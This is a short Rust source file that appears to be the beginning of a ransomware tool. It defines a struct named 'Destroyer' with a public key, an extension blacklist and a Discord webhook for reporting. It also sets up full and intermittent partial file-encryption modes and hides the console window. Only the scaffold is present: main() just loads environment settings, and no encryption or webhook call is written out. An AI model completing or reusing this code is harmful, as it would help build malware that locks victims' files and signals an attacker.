#![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window) 

mod pkg;
use std::{path::PathBuf};
use fluxencrypt::{Config, HybridCipher, env};
use fluxencrypt::keys::{KeyPair, public_key};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full, // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}

struct Destroyer {
    public_key : String,
    black_list_extensions : Vec<String>,
    discord_webhook : String,
}

impl Destroyer {
    fn new(public_key: String,) -> Result<Destroyer , String> {
        let discord_webhook = std::env::var("DISCORD_WEBOOK").map_err(|_| "DISCORD_WEBOOK not set in .env".to_string())?;

        Ok(Destroyer { 
            public_key,
            black_list_extensions: pkg::black_list(),
            discord_webhook,
        })
    }
}

fn main() {
    dotenvy::dotenv().ok();
}
